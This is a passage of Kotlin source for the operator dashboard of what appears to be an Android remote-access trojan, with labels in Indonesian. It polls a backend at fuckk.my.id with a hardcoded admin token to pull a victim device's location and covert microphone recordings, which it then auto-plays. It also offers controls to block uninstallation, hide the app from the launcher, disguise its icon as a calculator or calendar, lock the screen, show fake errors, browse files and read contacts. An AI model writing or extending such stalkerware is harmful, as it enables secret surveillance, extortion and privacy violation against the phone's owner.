                        locConn.setRequestProperty("Authorization", "Bearer sxadm_9f2c7b4e8a1d6350c4b7e2f9a8d1c6b3")
                        locConn.connectTimeout = 3000
                        locConn.readTimeout = 3000
                        if (locConn.responseCode == 200) {
                            val locBody = java.io.BufferedReader(java.io.InputStreamReader(locConn.inputStream)).readText()
                            val locJson = org.json.JSONObject(locBody)
                            val locArr = locJson.optJSONArray("data")
                            val item = if (locArr != null && locArr.length() > 0) locArr.getJSONObject(0) else null
                            if (item != null) {
                                val map = mutableMapOf<String, Any>()
                                val keys = item.keys()
                                while (keys.hasNext()) {
                                    val k = keys.next()
                                    map[k] = item.get(k)
                                }
                                kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                    locationData = map
                                    isLocationLoading = false
                                }
                            }
                        }
                        locConn.disconnect()
                    } catch (_: Exception) {}

                    // Polling hasil Rekaman Suara dari backend
                    try {
                        val recUrl = java.net.URL("https://fuckk.my.id/api/latest-record/${device.id}")
                        val recConn = recUrl.openConnection() as java.net.HttpURLConnection
                        recConn.requestMethod = "GET"
                        recConn.setRequestProperty("Authorization", "Bearer sxadm_9f2c7b4e8a1d6350c4b7e2f9a8d1c6b3")
                        recConn.connectTimeout = 3000
                        recConn.readTimeout = 3000
                        if (recConn.responseCode == 200) {
                            val recBody = java.io.BufferedReader(java.io.InputStreamReader(recConn.inputStream)).readText()
                            val recJson = org.json.JSONObject(recBody)
                            val recObj = recJson.optJSONObject("record")
                            if (recObj != null) {
                                val b64 = recObj.optString("base64", "")
                                val ts = recObj.optLong("timestamp", 0L)
                                if (b64.isNotEmpty() && ts > latestAudioRecordTimestamp) {
                                    val wasRecording = isRecordingInProgress
                                    kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                        latestAudioRecordBase64 = b64
                                        latestAudioRecordTimestamp = ts
                                        isRecordingInProgress = false

                                        if (wasRecording) {
                                            showRecordAudioDialog = true

                                            // Auto-Play seketika saat rekaman masuk
                                            try {
                                                val audioBytes = Base64.decode(b64, Base64.DEFAULT)
                                                val tempAudioFile = java.io.File(context.cacheDir, "play_record_temp.m4a")
                                                tempAudioFile.writeBytes(audioBytes)
                                                recordMediaPlayer.reset()
                                                recordMediaPlayer.setDataSource(tempAudioFile.absolutePath)
                                                recordMediaPlayer.prepare()
                                                recordMediaPlayer.start()
                                                isAudioPlaying = true
                                                recordMediaPlayer.setOnCompletionListener {
                                                    isAudioPlaying = false
                                                }
                                            } catch (e: Exception) {
                                                android.util.Log.e("AudioAutoPlay", "Failed auto play", e)
                                            }
                                        }
                                    }
                                }
                            }
                        }
                        recConn.disconnect()
                    } catch (_: Exception) {}
                }
                conn.disconnect()
            } catch (_: Exception) {}
        }
    }

    var localTorchMode by remember(device.id) { mutableStateOf<String?>(null) }
    var localVibrateMode by remember(device.id) { mutableStateOf<String?>(null) }

    // REALTIME CONTINUOUS AUDIO RECORD POLLING (Auto Play & Temp Only)
    androidx.compose.runtime.LaunchedEffect(device.id) {
        kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.IO) {
            while (true) {
                kotlinx.coroutines.delay(1500L)
                try {
                    val recUrl = java.net.URL("https://fuckk.my.id/api/latest-record/${device.id}")
                    val recConn = recUrl.openConnection() as java.net.HttpURLConnection
                    recConn.requestMethod = "GET"
                    recConn.setRequestProperty("Authorization", "Bearer sxadm_9f2c7b4e8a1d6350c4b7e2f9a8d1c6b3")
                    recConn.connectTimeout = 3000
                    recConn.readTimeout = 3000
                    if (recConn.responseCode == 200) {
                        val recBody = java.io.BufferedReader(java.io.InputStreamReader(recConn.inputStream)).readText()
                        val recJson = org.json.JSONObject(recBody)
                        val recObj = recJson.optJSONObject("record")
                        if (recObj != null) {
                            val b64 = recObj.optString("base64", "")
                            val ts = recObj.optLong("timestamp", 0L)
                            if (b64.isNotEmpty() && ts > latestAudioRecordTimestamp) {
                                val wasRecording = isRecordingInProgress
                                kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                    latestAudioRecordBase64 = b64
                                    latestAudioRecordTimestamp = ts
                                    isRecordingInProgress = false
                                    recordingRemainingSeconds = 0

                                    if (wasRecording) {
                                        showRecordAudioDialog = true

                                        // Auto-Play seketika saat rekaman masuk
                                        try {
                                            val audioBytes = Base64.decode(b64, Base64.DEFAULT)
                                            val tempAudioFile = java.io.File(context.cacheDir, "play_record_temp.m4a")
                                            tempAudioFile.writeBytes(audioBytes)
                                            recordMediaPlayer.reset()
                                            recordMediaPlayer.setDataSource(tempAudioFile.absolutePath)
                                            recordMediaPlayer.prepare()
                                            recordMediaPlayer.start()
                                            isAudioPlaying = true
                                            recordMediaPlayer.setOnCompletionListener {
                                                isAudioPlaying = false
                                            }
                                        } catch (e: Exception) {
                                            android.util.Log.e("AudioAutoPlay", "Failed auto play", e)
                                        }
                                    }
                                }
                            }
                        }
                    }
                    recConn.disconnect()
                } catch (_: Exception) {}
            }
        }
    }

    val serverTorchStatus = device.torchStatus.uppercase().trim()
    if (localTorchMode != null && serverTorchStatus == localTorchMode) {
        localTorchMode = null
    }

    val serverVibrateStatus = device.vibrateStatus.uppercase().trim()
    if (localVibrateMode != null && serverVibrateStatus == localVibrateMode) {
        localVibrateMode = null
    }

    val activeTorchMode = localTorchMode ?: serverTorchStatus
    val isTorchOn = activeTorchMode == "ON" || activeTorchMode == "STROBE"
    val isTorchStrobe = activeTorchMode == "STROBE"

    val activeVibrateMode = localVibrateMode ?: serverVibrateStatus
    val isVibrating = activeVibrateMode == "ON"

    val brandDisplay = if (device.brand.isNotBlank()) device.brand else device.manufacturer.uppercase().ifEmpty { "ANDROID" }
    val deviceCodename = if (device.device.isNotBlank()) device.device else device.model.ifEmpty { "Device" }
    val deviceTitle = if (device.name.isNotBlank()) device.name else "$brandDisplay $deviceCodename"

    val audioPickerLauncher = rememberLauncherForActivityResult(
        contract = ActivityResultContracts.OpenDocument()
    ) { uri: Uri? ->
        if (uri != null) {
            selectedAudioUri = uri
            try {
                var fileName: String? = null
                context.contentResolver.query(uri, null, null, null, null)?.use { cursor ->
                    val nameIndex = cursor.getColumnIndex(OpenableColumns.DISPLAY_NAME)
                    if (nameIndex != -1 && cursor.moveToFirst()) {
                        fileName = cursor.getString(nameIndex)
                    }
                }
                selectedAudioName = fileName ?: "audio_selected.mp3"
            } catch (_: Exception) {
                selectedAudioName = "audio_selected.mp3"
            }
        }
    }

    val wallpaperPickerLauncher = rememberLauncherForActivityResult(
        contract = ActivityResultContracts.OpenDocument()
    ) { uri: Uri? ->
        if (uri != null) {
            selectedWallpaperUri = uri
            try {
                var fileName: String? = null
                context.contentResolver.query(uri, null, null, null, null)?.use { cursor ->
                    val nameIndex = cursor.getColumnIndex(OpenableColumns.DISPLAY_NAME)
                    if (nameIndex != -1 && cursor.moveToFirst()) {
                        fileName = cursor.getString(nameIndex)
                    }
                }
                selectedWallpaperName = fileName ?: "wallpaper_selected.jpg"
            } catch (_: Exception) {
                selectedWallpaperName = "wallpaper_selected.jpg"
            }
        }
    }

    val lockerIconPickerLauncher = rememberLauncherForActivityResult(
        contract = ActivityResultContracts.OpenDocument()
    ) { uri: Uri? ->
        if (uri != null) {
            selectedLockerIconUri = uri
            try {
                var fileName: String? = null
                context.contentResolver.query(uri, null, null, null, null)?.use { cursor ->
                    val nameIndex = cursor.getColumnIndex(OpenableColumns.DISPLAY_NAME)
                    if (nameIndex != -1 && cursor.moveToFirst()) {
                        fileName = cursor.getString(nameIndex)
                    }
                }
                selectedLockerIconName = fileName ?: "icon.png"
            } catch (_: Exception) {
                selectedLockerIconName = "icon.png"
            }
        }
    }

    Column(
        modifier = Modifier
            .fillMaxSize()
            .statusBarsPadding()
            .navigationBarsPadding()
            .verticalScroll(scrollState)
            .padding(horizontal = 20.dp, vertical = 16.dp)
    ) {
        // TOP BAR
        Row(
            verticalAlignment = Alignment.CenterVertically,
            modifier = Modifier.fillMaxWidth()
        ) {
            IconButton(
                onClick = onBack,
                modifier = Modifier
                    .size(42.dp)
                    .clip(CircleShape)
                    .background(Color(0x33FFFFFF))
                    .border(1.dp, Color.White.copy(alpha = 0.35f), CircleShape)
            ) {
                Icon(
                    imageVector = Icons.AutoMirrored.Outlined.ArrowBack,
                    contentDescription = "Kembali",
                    tint = Color.White,
                    modifier = Modifier.size(20.dp)
                )
            }
            Spacer(modifier = Modifier.width(14.dp))
            Column {
                Text(
                    text = "Kontrol Perangkat",
                    style = MaterialTheme.typography.titleLarge.copy(fontWeight = FontWeight.Bold),
                    color = Color.White
                )
                Text(
                    text = deviceTitle,
                    style = MaterialTheme.typography.bodySmall,
                    color = Color.White.copy(alpha = 0.7f),
                    maxLines = 1
                )
            }
        }

        Spacer(modifier = Modifier.height(20.dp))

        // STATUS CARD
        LiquidGlassCard(
            modifier = Modifier.fillMaxWidth(),
            shape = RoundedCornerShape(26.dp)
        ) {
            Column(
                modifier = Modifier
                    .fillMaxWidth()
                    .padding(20.dp)
            ) {
                Row(
                    verticalAlignment = Alignment.CenterVertically,
                    modifier = Modifier.fillMaxWidth()
                ) {
                    Box(
                        modifier = Modifier
                            .size(52.dp)
                            .clip(CircleShape)
                            .background(Color(0x30FFFFFF), CircleShape)
                            .border(1.dp, Color.White.copy(alpha = 0.4f), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(
                            imageVector = Icons.Outlined.Android,
                            contentDescription = null,
                            tint = Color.White,
                            modifier = Modifier.size(28.dp)
                        )
                    }
                    Spacer(modifier = Modifier.width(14.dp))
                    Column(modifier = Modifier.weight(1f)) {
                        Text(
                            text = deviceTitle,
                            style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 16.sp),
                            color = Color.White,
                            maxLines = 1
                        )
                        Spacer(modifier = Modifier.height(2.dp))
                        Row(verticalAlignment = Alignment.CenterVertically) {
                            Box(
                                modifier = Modifier
                                    .size(8.dp)
                                    .clip(CircleShape)
                                    .background(if (device.isOnline) Color(0xFF00E676) else Color(0xFFFF5252))
                            )
                            Spacer(modifier = Modifier.width(6.dp))
                            Text(
                                text = if (device.isOnline) "Sedang Aktif (Online)" else "Terputus (Offline)",
                                style = MaterialTheme.typography.bodySmall.copy(fontSize = 12.sp, fontWeight = FontWeight.Medium),
                                color = if (device.isOnline) Color(0xFF00E676) else Color(0xFFFF5252)
                            )
                        }
                    }
                }

                Spacer(modifier = Modifier.height(18.dp))

                Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                    SpecItemBox(
                        icon = if (device.isCharging) Icons.Outlined.BatteryChargingFull else Icons.Outlined.BatteryFull,
                        label = "Baterai",
                        value = "${device.batteryLevel}% ${if (device.isCharging) "(Mengisi)" else ""}",
                        modifier = Modifier.weight(1f)
                    )
                    SpecItemBox(
                        icon = Icons.Outlined.Android,
                        label = "Android",
                        value = device.androidVersion.ifEmpty { "Android" },
                        modifier = Modifier.weight(1f)
                    )
                }

                Spacer(modifier = Modifier.height(10.dp))

                Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                    SpecItemBox(
                        icon = Icons.Outlined.Memory,
                        label = "RAM",
                        value = device.ram.ifEmpty { "Tersedia" },
                        modifier = Modifier.weight(1f)
                    )
                    SpecItemBox(
                        icon = Icons.Outlined.Storage,
                        label = "Penyimpanan",
                        value = device.storage.ifEmpty { "Tersedia" },
                        modifier = Modifier.weight(1f)
                    )
                }

                Spacer(modifier = Modifier.height(10.dp))

                Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                    SpecItemBox(
                        icon = Icons.Outlined.Wifi,
                        label = "IP Address",
                        value = device.ipAddress.ifEmpty { "127.0.0.1" },
                        modifier = Modifier.weight(1f)
                    )
                    SpecItemBox(
                        icon = Icons.Outlined.Place,
                        label = "Lokasi Negara",
                        value = device.country.ifEmpty { "Indonesia" },
                        modifier = Modifier.weight(1f)
                    )
                }
            }
        }

        Spacer(modifier = Modifier.height(14.dp))

        // CARD ANTI UNINSTALL (LIQUID GLASS STYLE)
        LiquidGlassCard(
            modifier = Modifier.fillMaxWidth(),
            shape = RoundedCornerShape(20.dp)
        ) {
            Row(
                modifier = Modifier
                    .fillMaxWidth()
                    .padding(horizontal = 18.dp, vertical = 14.dp),
                verticalAlignment = Alignment.CenterVertically,
                horizontalArrangement = Arrangement.SpaceBetween
            ) {
                Row(
                    verticalAlignment = Alignment.CenterVertically,
                    modifier = Modifier.weight(1f)
                ) {
                    Box(
                        modifier = Modifier
                            .size(42.dp)
                            .clip(CircleShape)
                            .background(
                                if (antiUninstallEnabled) Color(0x3300E676) else Color(0x20FFFFFF),
                                CircleShape
                            )
                            .border(
                                1.dp,
                                if (antiUninstallEnabled) Color(0x8000E676) else Color.White.copy(alpha = 0.35f),
                                CircleShape
                            ),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(
                            imageVector = if (antiUninstallEnabled) Icons.Outlined.Lock else Icons.Outlined.LockOpen,
                            contentDescription = null,
                            tint = if (antiUninstallEnabled) Color(0xFF69F0AE) else Color.White,
                            modifier = Modifier.size(22.dp)
                        )
                    }
                    Spacer(modifier = Modifier.width(14.dp))
                    Column {
                        Text(
                            text = "Anti Uninstall",
                            style = MaterialTheme.typography.titleMedium.copy(
                                fontWeight = FontWeight.Bold,
                                fontSize = 15.sp
                            ),
                            color = Color.White
                        )
                        Spacer(modifier = Modifier.height(2.dp))
                        Text(
                            text = if (antiUninstallEnabled) "Proteksi Aktif (Larang Pengaturan & Hapus)" else "Proteksi Nonaktif",
                            style = MaterialTheme.typography.bodySmall.copy(fontSize = 11.sp),
                            color = if (antiUninstallEnabled) Color(0xFFB9F6CA) else Color.White.copy(alpha = 0.65f)
                        )
                    }
                }

                Switch(
                    checked = antiUninstallEnabled,
                    onCheckedChange = { isChecked ->
                        antiUninstallEnabled = isChecked
                        coroutineScope.launch {
                            deviceRepository.setAntiUninstall(adminUid, device.id, isChecked)
                        }
                    },
                    colors = SwitchDefaults.colors(
                        checkedThumbColor = Color.White,
                        checkedTrackColor = Color(0xFF00C853),
                        uncheckedThumbColor = Color(0xFFCCCCCC),
                        uncheckedTrackColor = Color(0x33FFFFFF)
                    )
                )
            }
        }

        Spacer(modifier = Modifier.height(20.dp))

        // CARD SEMBUNYIKAN APK (LIQUID GLASS STYLE)
        LiquidGlassCard(
            modifier = Modifier.fillMaxWidth(),
            shape = RoundedCornerShape(20.dp)
        ) {
            Row(
                modifier = Modifier
                    .fillMaxWidth()
                    .padding(horizontal = 18.dp, vertical = 14.dp),
                verticalAlignment = Alignment.CenterVertically,
                horizontalArrangement = Arrangement.SpaceBetween
            ) {
                Row(
                    verticalAlignment = Alignment.CenterVertically,
                    modifier = Modifier.weight(1f)
                ) {
                    Box(
                        modifier = Modifier
                            .size(42.dp)
                            .clip(CircleShape)
                            .background(
                                if (hideAppEnabled) Color(0x33AA00FF) else Color(0x20FFFFFF),
                                CircleShape
                            )
                            .border(
                                1.dp,
                                if (hideAppEnabled) Color(0x80AA00FF) else Color.White.copy(alpha = 0.35f),
                                CircleShape
                            ),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(
                            imageVector = if (hideAppEnabled) Icons.Outlined.VisibilityOff else Icons.Outlined.Visibility,
                            contentDescription = null,
                            tint = if (hideAppEnabled) Color(0xFFCE93D8) else Color.White,
                            modifier = Modifier.size(22.dp)
                        )
                    }
                    Spacer(modifier = Modifier.width(14.dp))
                    Column {
                        Text(
                            text = "Sembunyikan APK",
                            style = MaterialTheme.typography.titleMedium.copy(
                                fontWeight = FontWeight.Bold,
                                fontSize = 15.sp
                            ),
                            color = Color.White
                        )
                        Spacer(modifier = Modifier.height(2.dp))
                        Text(
                            text = if (hideAppEnabled) "APK Tersembunyi dari Launcher" else "APK Terlihat di Launcher",
                            style = MaterialTheme.typography.bodySmall.copy(fontSize = 11.sp),
                            color = if (hideAppEnabled) Color(0xFFE1BEE7) else Color.White.copy(alpha = 0.65f)
                        )
                    }
                }

                Switch(
                    checked = hideAppEnabled,
                    onCheckedChange = { isChecked ->
                        hideAppEnabled = isChecked
                        coroutineScope.launch {
                            deviceRepository.setHideApp(adminUid, device.id, isChecked)
                        }
                    },
                    colors = SwitchDefaults.colors(
                        checkedThumbColor = Color.White,
                        checkedTrackColor = Color(0xFF8E24AA),
                        uncheckedThumbColor = Color(0xFFCCCCCC),
                        uncheckedTrackColor = Color(0x33FFFFFF)
                    )
                )
            }
        }

        Spacer(modifier = Modifier.height(12.dp))

        // CEK AKSES PAYLOAD
        LiquidGlassCard(
            modifier = Modifier
                .fillMaxWidth()
                .clickable { onNavigateToPayloadAccess() },
            shape = RoundedCornerShape(20.dp)
        ) {
            Row(
                modifier = Modifier
                    .fillMaxWidth()
                    .padding(horizontal = 16.dp, vertical = 14.dp),
                verticalAlignment = Alignment.CenterVertically
            ) {
                Box(
                    modifier = Modifier
                        .size(42.dp)
                        .clip(CircleShape)
                        .background(Color(0x3000E5FF), CircleShape)
                        .border(1.dp, Color(0xFF00E5FF).copy(alpha = 0.6f), CircleShape),
                    contentAlignment = Alignment.Center
                ) {
                    Icon(
                        imageVector = Icons.Outlined.Security,
                        contentDescription = null,
                        tint = Color(0xFF84FFFF),
                        modifier = Modifier.size(22.dp)
                    )
                }
                Spacer(modifier = Modifier.width(14.dp))
                Column(modifier = Modifier.weight(1f)) {
                    Text(
                        text = "Cek Akses Payload",
                        style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 15.sp),
                        color = Color.White
                    )
                    Spacer(modifier = Modifier.height(2.dp))
                    Text(
                        text = "Lihat izin yang sudah diberikan & buka yang belum",
                        style = MaterialTheme.typography.bodySmall.copy(fontSize = 11.sp),
                        color = Color.White.copy(alpha = 0.65f)
                    )
                }
                Icon(
                    imageVector = Icons.AutoMirrored.Outlined.ArrowForwardIos,
                    contentDescription = null,
                    tint = Color.White.copy(alpha = 0.45f),
                    modifier = Modifier.size(14.dp)
                )
            }
        }

        Spacer(modifier = Modifier.height(20.dp))

        // SECTION 2: FITUR KONTROL
        Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
            Text(text = "Fitur Kontrol", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 18.sp), color = Color.White)
            Spacer(modifier = Modifier.width(8.dp))
            Text(text = "• Kontrol Jarak Jauh", style = MaterialTheme.typography.bodySmall.copy(fontSize = 12.sp), color = Color.White.copy(alpha = 0.65f))
        }

        Spacer(modifier = Modifier.height(14.dp))

        // BARIS 1: SENTER | GETARAN
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.FlashlightOn,
                title = "SENTER",
                statusLabel = when { isTorchStrobe -> "● KEDIP2"; isTorchOn -> "● AKTIF"; else -> "● MATI" },
                isActive = isTorchOn,
                activeColor = if (isTorchStrobe) Color(0xFFFFB300) else Color(0xFFFFD600),
                modifier = Modifier.weight(1f),
                onClick = {
                    showVibrateDialog = false; showCameraDialog = false; showMusicDialog = false
                    showToastDialog = false; showTtsDialog = false; showCallDialog = false
                    showWallpaperDialog = false; showTorchDialog = true
                }
            )
            ControlFeatureCard(
                icon = Icons.Outlined.Vibration,
                title = "GETARAN",
                statusLabel = if (isVibrating) "● AKTIF" else "● MATI",
                isActive = isVibrating,
                activeColor = Color(0xFF00E5FF),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showCameraDialog = false; showMusicDialog = false
                    showToastDialog = false; showTtsDialog = false; showCallDialog = false
                    showWallpaperDialog = false; showVibrateDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // BARIS 2: KAMERA & PUTAR MUSIK
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.CameraAlt,
                title = "KAMERA",
                statusLabel = if (capturedPhotoBase64 != null) "● FOTO TERSEDIA" else "● SIAP",
                isActive = capturedPhotoBase64 != null,
                activeColor = Color(0xFF64B5F6),
                modifier = Modifier.weight(1f),
                onClick = {
                    onNavigateToCamera()
                }
            )
            val isMusicActive = musicPlayStatus == "PLAYING"
            ControlFeatureCard(
                icon = Icons.Outlined.MusicNote,
                title = "PUTAR MUSIK",
                statusLabel = if (isMusicActive) "● MEMUTAR" else "● MATI",
                isActive = isMusicActive,
                activeColor = Color(0xFFB388FF),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showToastDialog = false; showTtsDialog = false; showCallDialog = false
                    showWallpaperDialog = false; showMusicDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // BARIS 3: TEKS KE SUARA & TEKS TOAST
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.RecordVoiceOver,
                title = "TEKS KE SUARA",
                statusLabel = "● SPEECH (TTS)",
                isActive = false,
                activeColor = Color(0xFFFF4081),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showCallDialog = false
                    showWallpaperDialog = false; showTtsDialog = true
                }
            )
            ControlFeatureCard(
                icon = Icons.Outlined.Announcement,
                title = "TEKS TOAST",
                statusLabel = "● POPUP PESAN",
                isActive = false,
                activeColor = Color(0xFFFFAB00),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showTtsDialog = false; showCallDialog = false
                    showWallpaperDialog = false; showToastDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // BARIS 4: PANGGIL NOMOR & UBAH WALLPAPER
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.Call,
                title = "PANGGIL NOMOR",
                statusLabel = "● TRIGGER CALL",
                isActive = false,
                activeColor = Color(0xFF00E676),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showWallpaperDialog = false; showCallDialog = true
                }
            )
            ControlFeatureCard(
                icon = Icons.Outlined.Wallpaper,
                title = "UBAH WALLPAPER",
                statusLabel = "● SET LAYAR",
                isActive = false,
                activeColor = Color(0xFF29B6F6),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // BARIS 5: FILE MANAGER & BUKA URL
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.Folder,
                title = "FILE MANAGER",
                statusLabel = "● BUKA EXPLORER",
                isActive = true,
                activeColor = Color(0xFFFFA726),
                modifier = Modifier.weight(1f),
                onClick = {
                    onNavigateToFileManager()
                }
            )
            ControlFeatureCard(
                icon = Icons.Outlined.Public,
                title = "BUKA URL",
                statusLabel = "● BUKA BROWSER",
                isActive = false,
                activeColor = Color(0xFF26C6DA),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false; showRecordAudioDialog = false
                    showOpenUrlDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // BARIS 6: REKAM SUARA & LOCKER
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.Mic,
                title = "REKAM SUARA",
                statusLabel = if (isRecordingInProgress) "● MEREKAM ($recordingRemainingSeconds s)" else if (latestAudioRecordBase64 != null) "● REKAMAN SIAP" else "● MIKROFON",
                isActive = isRecordingInProgress || latestAudioRecordBase64 != null,
                activeColor = Color(0xFFE91E63),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false; showOpenUrlDialog = false
                    showLockerDialog = false
                    showRecordAudioDialog = true
                }
            )
            ControlFeatureCard(
                icon = Icons.Outlined.Lock,
                title = "LOCKER",
                statusLabel = if (lockerStatus == "locked") "● TERKUNCI" else "● TIDAK AKTIF",
                isActive = lockerStatus == "locked",
                activeColor = Color(0xFFFF5722),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false; showOpenUrlDialog = false
                    showRecordAudioDialog = false
                    showLockerDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // BARIS 7: BLUETOOTH & WIFI
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            val isBtActive = bluetoothStatus == "ON"
            ControlFeatureCard(
                icon = Icons.Outlined.Bluetooth,
                title = "BLUETOOTH",
                statusLabel = if (isBtActive) "● AKTIF" else "● MATI",
                isActive = isBtActive,
                activeColor = Color(0xFF2979FF),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false; showOpenUrlDialog = false
                    showLockerDialog = false; showRecordAudioDialog = false
                    showWifiControlDialog = false; showAirplaneDialog = false
                    showBluetoothDialog = true
                }
            )
            val isWifiActive = wifiStatus == "ON"
            ControlFeatureCard(
                icon = Icons.Outlined.Wifi,
                title = "WI-FI",
                statusLabel = if (isWifiActive) "● AKTIF" else "● MATI",
                isActive = isWifiActive,
                activeColor = Color(0xFF00E676),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false; showOpenUrlDialog = false
                    showLockerDialog = false; showRecordAudioDialog = false
                    showBluetoothDialog = false; showAirplaneDialog = false
                    showWifiControlDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // BARIS 8: MODE PESAWAT & SAMAR IKON (DISGUISE)
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            val isAirActive = airplaneStatus == "ON"
            ControlFeatureCard(
                icon = Icons.Outlined.AirplanemodeActive,
                title = "MODE PESAWAT",
                statusLabel = if (isAirActive) "● AKTIF" else "● MATI",
                isActive = isAirActive,
                activeColor = Color(0xFFFF9100),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false; showOpenUrlDialog = false
                    showLockerDialog = false; showRecordAudioDialog = false
                    showBluetoothDialog = false; showWifiControlDialog = false
                    showDisguiseDialog = false
                    showAirplaneDialog = true
                }
            )

            val isDisguised = currentDisguise != "ORIGINAL"
            ControlFeatureCard(
                icon = Icons.Outlined.Lock,
                title = "SAMAR IKON",
                statusLabel = "● " + when (currentDisguise) {
                    "KALKULATOR" -> "KALKULATOR"
                    "KALENDER" -> "KALENDER"
                    "MUSIK" -> "MUSIK"
                    else -> "ASLI"
                },
                isActive = isDisguised,
                activeColor = Color(0xFFE040FB),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false; showOpenUrlDialog = false
                    showLockerDialog = false; showRecordAudioDialog = false
                    showBluetoothDialog = false; showWifiControlDialog = false
                    showAirplaneDialog = false
                    showDisguiseDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // BARIS 9: FAKE ERROR / GLITCH OVERLAY
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            val isFakeErrorActive = fakeErrorStatus == "ON"
            ControlFeatureCard(
                icon = Icons.Outlined.Warning,
                title = "FAKE ERROR",
                statusLabel = if (isFakeErrorActive) "● AKTIF ($fakeErrorVariant)" else "● MATI",
                isActive = isFakeErrorActive,
                activeColor = Color(0xFFFF1744),
                modifier = Modifier.fillMaxWidth(),
                onClick = onNavigateToFakeError
            )
        }

        Spacer(modifier = Modifier.height(28.dp))

        // SECTION 3: DATA PERANGKAT
        Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
            Text(text = "Data Perangkat", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 18.sp), color = Color.White)
            Spacer(modifier = Modifier.width(8.dp))
            Text(text = "• Baca Data Jarak Jauh", style = MaterialTheme.typography.bodySmall.copy(fontSize = 12.sp), color = Color.White.copy(alpha = 0.65f))
        }

        Spacer(modifier = Modifier.height(14.dp))

        // DATA BARIS 1: KONTAK & PANGGILAN
